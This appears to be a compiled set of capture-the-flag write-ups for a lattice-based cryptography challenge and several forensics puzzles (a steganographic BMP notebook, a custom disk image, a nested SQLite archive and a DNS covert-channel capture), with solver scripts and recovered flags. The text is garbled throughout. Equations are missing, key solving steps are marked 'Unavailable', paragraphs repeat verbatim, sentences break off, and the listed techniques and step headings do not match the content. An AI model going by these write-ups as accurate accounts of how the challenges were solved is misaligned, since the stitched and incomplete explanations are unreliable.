Inspection of `cordyceps.py` establishes the challenge parameters: The generator creates twelve captures, one for each modulus in `Q`. Each capture contains rows of the form: where `t` is a profile index, `g` is a multiplier, `a` is a 38-element vector, and `b` is a six-element modular observation. The hidden profile is constructed from six small values and derived products: Each profile therefore has thirteen structured entries. The observation equation combines a random 38-dimensional component with a contribution from the structured profile and a 13-by-6 secret matrix.

**Core Mechanism:** For each modulus `q`, the generator creates two secret matrices: - `S`: 38 × 6 - `E`: 13 × 6 For each retained profile index `t`, it samples a random 38-element vector `a` and a multiplier `g`, then calculates each output component as: The same hidden profile set `H` is reused across all twelve captures, while the matrices are generated separately for each modulus. This shared structure makes a combined lattice-recovery approach possible.

## Chronological Investigation & Execution
### Step 1: Inspect the generator and capture structure.
The supplied files were `cordyceps.py` and `recovered_signal.json`. The generator established the dimensions, modulus list, profile construction, modular observation equation and transmission format.

*Script (`cordyceps.py`):*
```python
import hashlib
import hmac
import json
import os
import secrets
from pathlib import Path

Q = (8191, 8209, 8219, 8221, 8231, 8233, 8237, 8243, 8263, 8269, 8273, 8287)
M = 144
N = 38
C = 6
K = 13
rng = secrets.SystemRandom()


def random_matrix(rows, cols, modulus):
    return [[rng.randrange(modulus) for _ in range(cols)] for _ in range(rows)]


def profile():
    z = [rng.randrange(-2, 3) for _ in range(6)]
    return z + [z[i] * z[(i + 1) % 6] for i in range(6)] + [z[0] * z[2] * z[4]]


def encode_key(matrices, strains):
    packed = json.dumps([matrices, sorted(strains)], separators=(",", ":")).encode()
    return hashlib.sha256(b"CORDYCEPS/2\x00" + packed).digest()


def canonical_strain(values):
    sign = next((1 if v > 0 else -1 for v in values if v), 1)
    return [sign * v for v in values]


def seal(flag, key):
    nonce = secrets.token_bytes(16)
    stream = hashlib.shake_256(b"radio\x00" + key + nonce).digest(len(flag))
    ciphertext = bytes(a ^ b for a, b in zip(flag, stream))
    tag = hmac.digest(key, b"verify\x00" + nonce + ciphertext, "sha256")
    return [nonce.hex(), ciphertext.hex(), tag.hex()]


def generate(flag):
    H = [profile() for _ in range(M)]
    order = list(range(M))
    rng.shuffle(order)
    captures = []
    matrices = []
    for i, q in enumerate(Q):
        omitted = set(order[i * (M // len(Q)):(i + 1) * (M // len(Q))])
        S = random_matrix(N, C, q)
        E = random_matrix(K, C, q)
        matrices.append(S)
        rows = []
        for t in range(M):
            if t in omitted:
                continue
            a = random_matrix(1, N, q)[0]
            g = rng.randrange(1, q)
            b = [
                (
                    sum(x * s[j] for x, s in zip(a, S))
                    + g * sum(x * e[j] for x, e in zip(H[t], E))
                ) % q
                for j in range(C)
            ]
            rows.append([t, g, a, b])
        rng.shuffle(rows)
        captures.append([q, rows])
    return {"captures": captures, "transmission": seal(flag, encode_key(matrices, [canonical_strain([row[j] for row in H]) for j in range(6)]))}


if __name__ == "__main__":
    flag = os.environ["FLAG"].encode()
    print(json.dumps(generate(flag), separators=(",", ":")))
```

- Screenshot: Archive Checksums (`./evidence/when-the-network-went-dark/01-archive-checksums.png`)
- Screenshot: Capture Inspection (`./evidence/when-the-network-went-dark/01-capture-inspection.png`)

### Step 2: Combine the twelve modular captures.
Observations from all twelve moduli were combined into a common lattice. This exploited the shared hidden profile structure across captures rather than treating each modular system independently. **Exact lattice basis construction and reduction commands:** Unavailable.

- Screenshot: Generator Params Profile (`./evidence/when-the-network-went-dark/02-generator-params-profile.png`)

### Step 3: Apply LLL and recover the shared hidden profile space.
LLL lattice reduction was applied to recover the shared profile space. The six canonical strain vectors were reconstructed from that result. **Exact LLL output and solver implementation:** Unavailable.

- Screenshot: Seal Generate Logic (`./evidence/when-the-network-went-dark/03-seal-generate-logic.png`)

### Step 4: Reconstruct the secret matrices.
The recovered profile information was used to reconstruct all twelve secret matrices, corresponding to the twelve modular captures. **Intermediate matrix dumps:** Unavailable.

- Screenshot: Recovered Signal Summary (`./evidence/when-the-network-went-dark/04-recovered-signal-summary.png`)

### Step 5: Regenerate the encryption key.
The recovered matrices and sorted canonical strain vectors were serialized using compact JSON and hashed with the `CORDYCEPS/2` domain-separation prefix, exactly as implemented by `encode_key()`.

- Screenshot: Recorded Flag Length Check (`./evidence/when-the-network-went-dark/05-recorded-flag-length-check.png`)

### Step 6: Decrypt and authenticate the transmission.
The nonce and ciphertext were used to regenerate the SHAKE-256 stream and recover the plaintext. The HMAC-SHA256 tag was recomputed over the `verify` prefix, nonce and ciphertext. The recovered result reports that the computed HMAC-SHA256 exactly matched the authentication tag.

## Verified Flag
```text
BYPASS{the_infection_outlived_the_network_bb44fd920c4bb893a5893dbd70065310}
```

## Takeaway
Deterministic verification across all Cryptography stages recovered When the Network Went Dark.

---

## Forensics

### A Photograph of Sarah

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** AES-GCM, Lattice / LLL, RSA, GF(2) / Linear Algebra

## Challenge Description
> **A Photograph for Sarah** Among the belongings left behind in an abandoned house, Joel finds a contact sheet with paired photographs. Several of the exposures look distorted, while others have tiny differences that seem deliberate. Someone used the surviving image record to preserve a message that could not safely be written on paper.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/A%20Photograph%20of%20Sarah)

## Triage & Core Vulnerability Summary
The objective is to recover a hidden flag from a multi-stage forensic/steganographic BMP file. The image contains an embedded trailing payload (`PHOT4`) holding calibration metadata for 8 paired `19×19` grayscale image panels and a 21-page encrypted notebook (`sealed field notes`). Solving the BMP panels produces the initial 40-byte hex token, which decrypts page 1. Each subsequent page `1..20` is a self-contained algorithmic/forensic puzzle whose exact canonical answer decrypts the next page, culminating in page 21 containing the literal flag.

Inspecting `A_Photograph_for_Sarah.bmp` revealed a major discrepancy between the file size on disk and the BMP header's declared size: - BMP pixel dimensions: `312 × 19` (`24 bpp`), row stride `936` bytes (`312 × 3`, no padding required). - Declared BMP size (`cbSize`): `17,838` bytes (`54`-byte header + `17,784` bytes of pixel data). - Trailing data length: `715,774 - 17,838 = 697,936` bytes.

**Core Mechanism:** 1. **Stage 0 — Paired BMP Panels:** - The `312 × 19` image holds 8 panels left to right, each consisting of a `19×19` reference sub-panel, a 1-column gap, and a `19×19` transformed negative sub-panel (`8 × (19 + 1 + 19) = 312`). - Coordinates are top-left (`y = 0` at top), whereas the BMP has positive height (`19`) and is stored bottom-up (`bmp_y = h - 1 - y`). All RGB channels are equal (`r == g == b`). - For each panel, calibration tuples `[x, y, X, Y]` define unchanged pixels under: - Coordinate transform mod `19`: X ≡ ax + by + c pmod19, Y ≡ dx + ey + f pmod19.

## Chronological Investigation & Execution
### Step 1: Page 1 — Shuffled Plate Pairs (BMP Fiducial Lattices)
- *Evidence:* 4 pairs of exposed/reference BMPs + `plate-card.json` (`fiducial_bgr: [[13,249,51],[241,17,74],[42,69,251]]`, `combined_crc32: 721460532`). - *Method:* Found exact axis-aligned orthogonal integer-pixel basis vectors `(u, v)` per plate with all logical cells `1..15, 1..15` in bounds, tested channel offset `c in {0,1,2}` for...

```bash
ls -la media_1798320745880_c32e8c44.bmp && file media_1798320745880_c32e8c44.bmp
```

- Screenshot: Bmp Hidden Payload (`./evidence/a-photograph-of-sarah/01-bmp-hidden-payload.png`)

### Step 2: Page 2 — Star Plate Similarity Registration
- *Evidence:* `catalog.json` (1,100 stars), `plate.json` (98 detections, 5 unlabeled fiducials, 60 candidate IDs, `genuine_stars: 42`, `scale_bounds: [0.8, 2.4]`, `matching_tolerance: 4.0`).

```python
import json, hashlib, hmac, base64, struct, zlib

with open("phot4.json") as f:
    NB = json.load(f)["notebook"]
SALT = bytes.fromhex(NB["salt"])

def decrypt_and_save(n, prev_answer):
    page = NB["pages"][n-1]
    assert page["number"] == n
    key = hashlib.sha256(prev_answer.encode("utf-8") + SALT).digest()
    ct = base64.b64decode(page["body"])
    ks = bytearray()
    counter = 0
    while len(ks) < len(ct):
        ks.extend(hmac.new(key, struct.pack(">HI", n, counter), hashlib.sha256).digest())
        counter += 1
    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks)))
    assert hashlib.sha256(pt).hexdigest() == page["sha256"], f"SHA mismatch on page {n}"
    text = pt.decode("utf-8")
    with open(f"page_{n:02d}.txt", "w") as f:
        f.write(text)
    print(f"=== PAGE {n} (len={len(text)}) ===")
    try:
        obj = json.loads(text)
        print("Description:\n", obj.get("description", ""))
        for k, v in obj.items():
            if k in ("description", "evidence"):
                continue
            print(f"  {k}: {v}")
        if "evidence" in obj:
            print("Evidence:")
            for e in obj["evidence"]:
                extra = ""
                if "base64" in e: extra += f" b64={len(e['base64'])}"
                if "json" in e: extra += f" json_keys={list(e['json'].keys()) if isinstance(e['json'], dict) else type(e['json']).__name__}"
                if "text" in e: extra += f" text_len={len(e['text'])}"
                print(f"  - {e.get('name')} keys={list(e.keys())}{extra}")
    except Exception:
        print(text[:2000])
```

*Output (notebook-output.txt):*
```text
Notebook pages: 21
Recovered canonical answers: 20
Mode: cached-answer replay

Page 01:  526458 bytes | SHA256 VERIFIED
Page 02:   24625 bytes | SHA256 VERIFIED
Page 03:   15028 bytes | SHA256 VERIFIED
Page 04:  117011 bytes | SHA256 VERIFIED
Page 05:    2582 bytes | SHA256 VERIFIED
Page 06:   10313 bytes | SHA256 VERIFIED
Page 07:   11767 bytes | SHA256 VERIFIED
Page 08:    7583 bytes | SHA256 VERIFIED
Page 09:    3232 bytes | SHA256 VERIFIED
Page 10:    4178 bytes | SHA256 VERIFIED
Page 11:    1859 bytes | SHA256 VERIFIED
Page 12:    5029 bytes | SHA256 VERIFIED
Page 13:     989 bytes | SHA256 VERIFIED
Page 14:    6266 bytes | SHA256 VERIFIED
Page 15:   38459 bytes | SHA256 VERIFIED
Page 16:    7325 bytes | SHA256 VERIFIED
Page 17:   63344 bytes | SHA256 VERIFIED
Page 18:    1634 bytes | SHA256 VERIFIED
Page 19:   70087 bytes | SHA256 VERIFIED
Page 20:    3885 bytes | SHA256 VERIFIED
Page 21:      43 bytes | SHA256 VERIFIED

Final SHA256: aedc7cff84167c710e65194061edc26d6794fb38c1f3ca672256e79596cd4c3c
All 21 notebook pages verified.
FLAG: BYPASS_CTF{4_m3m0ry_7h3_w0rld_c4nn07_3r453}
```

- Screenshot: Native Token Recovery (`./evidence/a-photograph-of-sarah/02-native-token-recovery.png`)

### Step 3: Page 3 — Dual-Instrument Affine Integer Model
- *Evidence:* `calibration.json` (16 feature pairs with 3 faults, 56 gain readings with 5 faults, `gain_options: [2,3,4,5]`, `bias_bounds: [-65,65]`, `quantum: 11`), `instrument-a.json` (48 rows, `bad_count: 25`), `instrument-b.json` (110 rows, `bad_count: 37`).

- Screenshot: Notebook Flag Recovery (`./evidence/a-photograph-of-sarah/03-notebook-flag-recovery.png`)

### Step 4: Page 4 — 7×7 Rotated PPM Mural Jigsaw
- *Evidence:* `mural-card.json` (`size: 7`, `anchor: 'LV93HWJS'`, `threshold: 228`) and 49 `24×24` P6 PPM tiles. - *Method:* Extracted clockwise 22-pixel non-corner edges, classified dark exterior edges (all channels `<= 6`), precomputed right/down edge compatibility (`L1 <= 228` with reversed neighbor edge), and solved via backtracking...

### Step 5: Page 5 — Fault-Tolerant GF(2) Affine Binary Encoder
- *Evidence:* `binary-calibration.json` (`width: 20`, 95 `[input, output]` traces, 47 capture blocks, `max_faults_per_output_bit: 9`). - *Method:* For each output bit `0..19`, randomly sampled `21` traces and solved over GF(2) for the parity mask and constant bit, accepting solutions with `<= 9` mismatches (all recovered bits had only...

### Step 6: Page 6 — 3D Survey Frame Network & Beacon Trilateration
- *Evidence:* `relative-control.json` (frames `F0..F4`, `scales: [1,2,3]`, 78 ties, 10 genuine per pair), `beacon-ranges.json` (35 stations, `genuine_ranges: 17`, `bounds: [-1500,1500]`).

### Step 7: Page 7 — Polynomial Erasure-Coded Shards over GF(257)
- *Evidence:* `rack-card.json` (`field: 257`, `degree: 7`, `value_columns: 20`, `corrupt_per_group: 2`) and 96 binary shards grouped into 8 tags of 12 shards each. - *Method:* Tested all subsets of 8 shards per group, performed Lagrange interpolation mod `257` on column 0 to isolate the 2 corrupt shards, recovered all 20 columns...

## Verified Flag
```text
BYPASS_CTF{4_m3m0ry_7h3_w0rld_c4nn07_3r453}
```

## Takeaway
Deterministic verification across all Forensics stages recovered A Photograph of Sarah.

---

### Ashen Testament

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> `Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. **Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `PLF2`):** A dual-medium, clock-offset, hash-chained record log (with decoy forks and...

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/Ashen%20Testament)

## Triage & Core Vulnerability Summary
`Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. **Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `PLF2`):** A dual-medium, clock-offset, hash-chained record log (with decoy forks and corrupted sectors) that hides a zlib-compressed dispatch token (`DISPATCH-...`). 2. **Layer 2 (`PLV4` / `PLX4` / `PLR4`):** A 55-stage chained archive where each `PLX4` stream is encrypted by XORing with `SHAKE256("AT" || u32be(sequence) || previous)` and zlib-compressed.

Running `file` and `ls -lh` showed `Ashen_Testament.img` is a `2.3M` raw binary file (`data`). Dumping the first 512 bytes with `xxd -l 512` revealed a custom `ASHN2` header with a 32-byte digest and an inline format specification: Scanning 4-byte sector prefixes across all `4,530` sectors revealed: - `ASHN`: 1 sector (sector `0`) - `CLK2`: 30 sectors (sectors `22`–`1223`, 15 per medium, all CRC32-valid) - `HIX2`: 120 sectors (sectors `7`–`1332`, 5 entries per sequence `0..23`, all CRC32-valid) - `PLF2`: 288 sectors (sectors `5`–`1335`, 240 CRC32-valid = 120 per medium, 48 bad CRC) - `PLV4`:...

**Core Mechanism:** 1. **Layer 1 (`ASHN2` Chain):** - `CLK2` gave `diff = local - reference` constant on 12/15 readings per medium (`+4311` on medium 0, `+6340` on medium 1), with 3 outliers per medium. - `PLF2` timestamps exhibited uniform integer jitter in `[-3, +3]` around `tick + offset` (with `HIX2` ticks spaced by `1200` from `190000` to `217600`).

## Chronological Investigation & Execution
### Step 1: Challenge Overview
`Ashen_Testament.img` is a custom 512-byte-sector forensic disk image containing two sequential layers: 1. **Layer 1 (`ASHN2` / `CLK2` / `HIX2` / `PLF2`):** A dual-medium, clock-offset, hash-chained record log (with decoy forks and corrupted sectors) that...

*Script (`recover_dispatch.py`):*
```python
import struct, zlib, hashlib
from pathlib import Path
from collections import defaultdict, Counter

b = Path("../Ashen_Testament.img").read_bytes()
sectors = [b[i:i+512] for i in range(0,len(b),512)]

clocks = defaultdict(list)
fragments = defaultdict(list)
headers = []

for s in sectors:
    if s[:4] == b"CLK2":
        if zlib.crc32(s[:13]) == int.from_bytes(s[13:17],"big"):
            m, ref, local = struct.unpack(">BII",s[4:13])
            clocks[m].append(local-ref)

offsets = {
    m: Counter(v).most_common(1)[0][0]
    for m,v in clocks.items()
}

for s in sectors:
    if s[:4] == b"PLF2":
        if zlib.crc32(s[:25]) == int.from_bytes(s[25:29],"big"):
            m,t = struct.unpack(">BI",s[4:9])
            q = round((t-offsets[m]-190000)/1200)
            fragments[m,q].append(s[9:25])

    if s[:4] == b"HIX2":
        if zlib.crc32(s[:82]) == int.from_bytes(s[82:86],"big"):
            headers.append(s)

records = {}

for s in headers:
    q,t = struct.unpack(">HI",s[4:10])
    prev = s[18:50]
    digest = s[50:82]

    for a in fragments[0,q]:
        for c in fragments[1,q]:
            payload = bytes(x^y for x,y in zip(a+c,prev))

            if hashlib.sha256(s[4:50]+payload).digest() == digest:
                records[digest] = (q,prev,payload)

terminal = b[6:38]
current = terminal
chain = []

while current in records:
    q,current,payload = records[current]
    chain.append((q,payload))

chain.reverse()

assert len(chain) == 24
assert [q for q,p in chain] == list(range(24))

chunks = sorted(
    (p[1],p[3:3+p[2]])
    for q,p in chain if p[:1] == b"D"
)

compressed = b"".join(p for i,p in chunks)
dispatch = zlib.decompress(compressed).decode()

Path("dispatch.txt").write_text(dispatch)
Path("chain_payload.bin").write_bytes(compressed)

print("=== HASH-CHAIN RECONSTRUCTION ===")
print("Recovered clock offsets:", offsets)
print("SHA256-verified records:", len(records))
print("Trusted chain length:", len(chain))
print("Terminal digest:", terminal.hex())
print("Data sequences:", [q for q,p in chain if p[:1] == b"D"])
print("Data chunks:", len(chunks))
print("Zlib decompression: PASSED")
print("\nRecovered dispatch:", dispatch)
```

- Screenshot: Disk Image Inspection (`./evidence/ashen-testament/01-disk-image-inspection.png`)

### Step 2: Initial Observations
Running `file` and `ls -lh` showed `Ashen_Testament.img` is a `2.3M` raw binary file (`data`). Dumping the first 512 bytes with `xxd -l 512` revealed a custom `ASHN2` header with a 32-byte digest and an inline format specification: Scanning 4-byte sector...

*Script (`driver.py`):*
```python
#!/usr/bin/env python3
import struct, zlib, hashlib, json, sys, os
from collections import defaultdict

IMG_PATH = '../Ashen_Testament.img'
STATE_PATH = 'state.json'

_PLX_CACHE = None

def load_plx():
    global _PLX_CACHE
    if _PLX_CACHE is not None:
        return _PLX_CACHE
    data = open(IMG_PATH, 'rb').read()
    n_sec = len(data) // 512
    plx_by_a = defaultdict(dict)
    plx_total_c = {}
    for i in range(n_sec):
        sec = data[i*512:(i+1)*512]
        if sec[:4] != b'PLX4':
            continue
        a, b, c, length = struct.unpack('>HHHH', sec[4:12])
        if 12 + length + 4 > 512:
            continue
        crc = struct.unpack('>I', sec[12+length:12+length+4])[0]
        if crc != (zlib.crc32(sec[:12+length]) & 0xffffffff):
            continue
        plx_by_a[a][b] = sec[12:12+length]
        plx_total_c[a] = c
    _PLX_CACHE = {a: b''.join(plx_by_a[a][b] for b in range(plx_total_c[a])) for a in plx_by_a}
    return _PLX_CACHE

def unpack_stage(seq, prev_str):
    plx = load_plx()
    ct = plx[seq]
    ks = hashlib.shake_256(b'AT' + struct.pack('>I', seq) + prev_str.encode('utf-8')).digest(len(ct))
    pt = bytes(x ^ y for x, y in zip(ct, ks))
    inf = zlib.decompress(pt)
    if not inf.startswith(b'PLR4'):
        return None, inf
    off = 4
    recs = []
    while off < len(inf):
        hlen, fcnt = struct.unpack('>II', inf[off:off+8])
        off += 8
        hdr = json.loads(inf[off:off+hlen].decode('utf-8'))
        off += hlen
        files = {}
        for _ in range(fcnt):
            nlen, fsz = struct.unpack('>HI', inf[off:off+6])
            off += 6
            name = inf[off:off+nlen].decode('utf-8')
            off += nlen
            body = inf[off:off+fsz]
            off += fsz
            files[name] = body
        recs.append((hdr, files))
    return recs, inf

def load_state():
    if os.path.exists(STATE_PATH):
        return json.load(open(STATE_PATH))
    return {
        "prevs": {
            "1": "DISPATCH-84FB9CCE9CC18DAB6F7C19E1EE1869C4F111ABEA6723CC54",
            "2": "VR6BXLVEF5XUYHQL7SL39XB3ABJSC6DF9WHVFSTZN5XS82TH\nY7CMU7TAR9NNQ99K78KM7KYDH9NBJ3PZAFVT6RGNWWX49UBZ28SB6FGYUZNDMGBYRC45SH6SU9Z6P4F8ECWXJG2N5UXZUUXF6SVNQHYVM8HK553JTUX7Q9KDWP2UL2PCD5GEHQCSVW5L7EC3UPDNDTMRX9CJU9LTNPX5RQ2LBWAN5CKDBFTM3TVA8KXLBL3KYJ8D9Z7A3B7PGYLH6WY9L7NXENBP5BUVDNR76T66AFPJ4W66WHBHFHSETAXYVGW59WMURQB6HYTW4ZAXZWJKYAXYA36DPN3WQNWTXNDF2GC8A94JLEAP6FTX64BYNE6C4J7AKJFERQUSJS3C9BT3K57ZNQZFTUDYRW3G8YPTYLNUFUX2A92C6YKDNDWAFPSUJX2JZBA8KEGJLVSEEP4EHWDV4CGNNPPLPPTJ385WGLFQCG8L6BS64QCDPPNXP2NERCFSAB4QFN5T8XHC9V2AGR7NABAJV7F6W3LEBQ354FTTFJJB7YT8B93673NPVV7U32AEL9RDG6G4LFK36G9QHEFVW4F6UZAPFXKWZZBHMS6N445CJKAEZ2GSX9UL8HCN7BFV3LXT9XTMSE3GEXVWWRRSZPKSQMPM5AFSBGWR6KNXAB9ANANQRG4AVS5JHFJ5KZBSC9PW3NHFCZX9R8CHV238RWMUGFS8UWMR9FWT5BRHJC96Q6MUZXJ3GXKLNPNCQTJMZFBLNG5U746DCLABQRZ79E3JFDYRAMAPJ2AXFAPTQN5JMQPZ545QBGVTEVNBJNQ5MSQKPJE4NYNQUCXLHNRE5ZAGUTR35MV3H86HJRRUDPXH6JXTMZ2MSGX3H4ECF4KXTJE5PSYXU75XX75VGT35RY97QNQS74VSATENYVPYDJFAZX27VRMUWWLZRCLQLCFBQH9GN6MMNPPB3YWT7D6UY79QEXLQURJEBKFFJEXPJDJF9M54U274CB9CQKRQ9E5W9EZFGTN3CLS68K7B53KNRT7NY64AF94VU9GZVGJH"
        }
    }

def save_state(st):
    json.dump(st, open(STATE_PATH, 'w'), indent=2)

def inspect(seq):
    st = load_state()
    prev = st["prevs"][str(seq)]
    recs, inf = unpack_stage(seq, prev)
    if recs is None:
        print(f"=== STAGE {seq} TERMINAL ===")
        print(inf.decode('utf-8', errors='replace'))
        return
    print(f"=== STAGE {seq}: {len(recs)} records ===")
    for i, (hdr, files) in enumerate(recs):
        print(f"\n--- Rec {i+1}: {hdr.get('record')} ---")
        print(hdr.get('specification', ''))
        for name, body in files.items():
            if len(body) <= 2000:
                try:
                    txt = body.decode('utf-8')
                    print(f"  FILE {name} ({len(body)}B):\n{txt}")
                except Exception:
                    print(f"  FILE {name} ({len(body)}B binary): {body[:64].hex()}")
            else:
                print(f"  FILE {name} ({len(body)}B): preview={body[:120]!r}")

if __name__ == '__main__':
    inspect(int(sys.argv[1]))
```

*Output (dispatch-output.txt):*
```text
=== HASH-CHAIN RECONSTRUCTION ===
Recovered clock offsets: {0: 4311, 1: 6340}
SHA256-verified records: 120
Trusted chain length: 24
Terminal digest: d476099a08e7d7b90ee997a85f99508132c27156ca891c4192d253d6b1c50f88
Data sequences: [3, 9, 17]
Data chunks: 3
Zlib decompression: PASSED

Recovered dispatch: DISPATCH-84FB9CCE9CC18DAB6F7C19E1EE1869C4F111ABEA6723CC54
```

- Screenshot: Sector Clock Calibration (`./evidence/ashen-testament/02-sector-clock-calibration.png`)

### Step 3: Technical Analysis
1. **Layer 1 (`ASHN2` Chain):** - `CLK2` gave `diff = local - reference` constant on 12/15 readings per medium (`+4311` on medium 0, `+6340` on medium 1), with 3 outliers per medium.

*Script (`replay_all.py`):*
```python
import json
from pathlib import Path
from driver import load_plx, unpack_stage

state = json.loads(Path("state.json").read_text())
prevs = state["prevs"]

streams = load_plx()

assert sorted(streams) == list(range(1,56))

dispatch = Path("dispatch.txt").read_text().strip()
assert prevs["1"] == dispatch

print("=== PLX4 ARCHIVE REASSEMBLY ===")
print("Complete streams:", len(streams))
print("Total ciphertext bytes:", sum(map(len,streams.values())))
print("Initial dispatch verification: PASSED")
print("Mode: original cached-answer replay\n")

total = 0

for seq in range(1,56):
    records, payload = unpack_stage(seq,prevs[str(seq)])

    if seq < 55:
        assert records is not None
        assert len(records) == 2
        total += len(records)

        print(f"Stage {seq:02d}: 2 records | DECRYPTED")

    else:
        assert records is None

        print("\n=== STAGE 55 TERMINAL ===")
        print("Total technical records:", total)
        print("Successfully decrypted stages:", seq)
        print("FLAG:", payload.decode())

assert total == 108
```

*Output (solver-output.txt):*
```text
=== PLX4 ARCHIVE REASSEMBLY ===
Complete streams: 55
Total ciphertext bytes: 1265732
Initial dispatch verification: PASSED
Mode: original cached-answer replay

Stage 01: 2 records | DECRYPTED
Stage 02: 2 records | DECRYPTED
Stage 03: 2 records | DECRYPTED
Stage 04: 2 records | DECRYPTED
Stage 05: 2 records | DECRYPTED
Stage 06: 2 records | DECRYPTED
Stage 07: 2 records | DECRYPTED
Stage 08: 2 records | DECRYPTED
Stage 09: 2 records | DECRYPTED
Stage 10: 2 records | DECRYPTED
Stage 11: 2 records | DECRYPTED
Stage 12: 2 records | DECRYPTED
Stage 13: 2 records | DECRYPTED
Stage 14: 2 records | DECRYPTED
Stage 15: 2 records | DECRYPTED
Stage 16: 2 records | DECRYPTED
Stage 17: 2 records | DECRYPTED
Stage 18: 2 records | DECRYPTED
Stage 19: 2 records | DECRYPTED
Stage 20: 2 records | DECRYPTED
Stage 21: 2 records | DECRYPTED
Stage 22: 2 records | DECRYPTED
Stage 23: 2 records | DECRYPTED
Stage 24: 2 records | DECRYPTED
Stage 25: 2 records | DECRYPTED
Stage 26: 2 records | DECRYPTED
Stage 27: 2 records | DECRYPTED
Stage 28: 2 records | DECRYPTED
Stage 29: 2 records | DECRYPTED
... (output truncated; see full log in repo)
```

- Screenshot: Hash Chain Dispatch (`./evidence/ashen-testament/03-hash-chain-dispatch.png`)

### Step 4: Solution Walkthrough
Step 1: Identify file type, header, and sector layout This confirmed 512-byte big-endian sectors, the `ASHN2` header digest (`d476099a08e7d7b90ee997a85f99508132c27156ca891c4192d253d6b1c50f88`), and the record formats for `CLK2`, `HIX2`, and `PLF2`.

- Screenshot: Archive Flag Recovery (`./evidence/ashen-testament/04-archive-flag-recovery.png`)

### Step 5: Solution Script / Proof of Concept
Core reusable driver used to cache `PLX4` streams, decrypt `SHAKE256` stages, and parse repeated `PLR4` records ([driver.py](file://driver.py)): *(Note: Individual stage-solving scripts were executed inline via `python3 - <<'EOF'` heredocs against `driver.py`...

### Step 6: Result
Every one of the 55 stages (`1`–`55`) unlocked and verified cleanly end-to-end against `Ashen_Testament.img`. Stage 55 returned the terminal UTF-8 flag: - `Stage 55` verification output: `=== STAGE 55 TERMINAL ===`...

## Verified Flag
```text
BYPASS_CTF{ashen_testament_f2bb92ca22d2d6683f745cf3da6b7e86}
```

## Takeaway
Deterministic verification across all Forensics stages recovered Ashen Testament.

---

### Boston Ash Archive

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, Reed-Solomon / ECC, SQLite Forensics, SQLi / Web

## Challenge Description
> 3.1 Read-Only Triage & Three Nested SQLite Volumes Forensic hygiene begins by opening Boston_Ash_Archive.sqlite strictly in read-only mode (or working on verified copies) so original timestamps, WAL/journal artifacts, and carved fragments remain untouched.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/boston-ash-archive)

## Triage & Core Vulnerability Summary
3.1 Read-Only Triage & Three Nested SQLite Volumes Forensic hygiene begins by opening Boston_Ash_Archive.sqlite strictly in read-only mode (or working on verified copies) so original timestamps, WAL/journal artifacts, and carved fragments remain untouched. Enumerating all tables, hidden metadata entries, and embedded binary blobs reveals three nested SQLite volumes that must be reconstructed in order: Volume 1 (GF(256) Reed-Solomon): Damaged archive sectors are repaired using GF(256) Reed-Solomon decoding, restoring a valid SQLite header and...

Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Nested SQLite Volumes, sealed_evidence & 20-Stage PLR4 Chain. Figure 5.2 — User-Provided V

**Core Mechanism:** 3.1 Read-Only Triage & Three Nested SQLite Volumes Forensic hygiene begins by opening Boston_Ash_Archive.sqlite strictly in read-only mode (or working on verified copies) so original timestamps, WAL/journal artifacts, and carved fragments remain untouched.

## Chronological Investigation & Execution
### Step 1: Boston Ash Archive
Approach-First Nested SQLite & Cryptographic Forensics: GF(256) Reed-Solomon Recovery, XOR-Delta Journal Reconstruction, RBL7 Linking & 20-Stage Chained PLR4 Solving

### Step 2: Executive Summary
Boston Ash Archive models a burned FEDRA administrative wing archive containing damaged sector fragments, competing revisions, and references to missing records inside Boston_Ash_Archive.sqlite (675,840 bytes).

### Step 3: Remediation & Lessons Learned
Read-Only Evidence Handling: Always inspect archives and SQLite databases in read-only mode (or hash-verified working copies) so carved fragments, unallocated pages, and journal deltas are never overwritten.

## Verified Flag
```text
BYPASS_CTF{c1nd3r5_c4nn07_8ury_7ru7h}
```

## Takeaway
Systematic Forensics analysis and verification resolved Boston Ash Archive.

---

### Crosstalk

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** RANSAC, PCAP / Network, Heap / ROP Pwn

## Challenge Description
> Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption. Figure 5.2 — User-Provided Verification Screenshot displaying the recovered flag.

File: Artifact required

## Triage & Core Vulnerability Summary
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption. Figure 5.2 — User-Provided Verification Screenshot displaying the recovered flag.

**Core Mechanism:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): PCAP Wire Audit, TXID Key Extraction, and SHA-256 CTR Decryption. Figure 5.2 — User-Provided Verification Screenshot displaying the recovered flag.

## Chronological Investigation & Execution
### Step 1: Crosstalk
Approach-First Network & Crypto Forensics: DNS Transaction ID Covert Channel, Wire-Level Variance Audit & SHA-256 Counter-Mode Keystream Recovery

### Step 2: Executive Summary
Crosstalk pairs two unmodified forensic artifacts: a 2,072-byte network packet capture (capture.pcap) containing 16 outbound DNS queries and a 512-byte encrypted payload blob (dump.bin).

### Step 3: Artifact & Hash Ledger
Both source files were inspected in read-only mode on disk and re-hashed after decryption to guarantee zero mutation: 3. PCAP Wire Audit & Covert Key Extraction (capture.pcap) A full wire audit of capture.pcap confirms 16 identical-length 112-byte UDP/DNS A-query packets (total...

### Step 4: Lessons Learned & Hardening
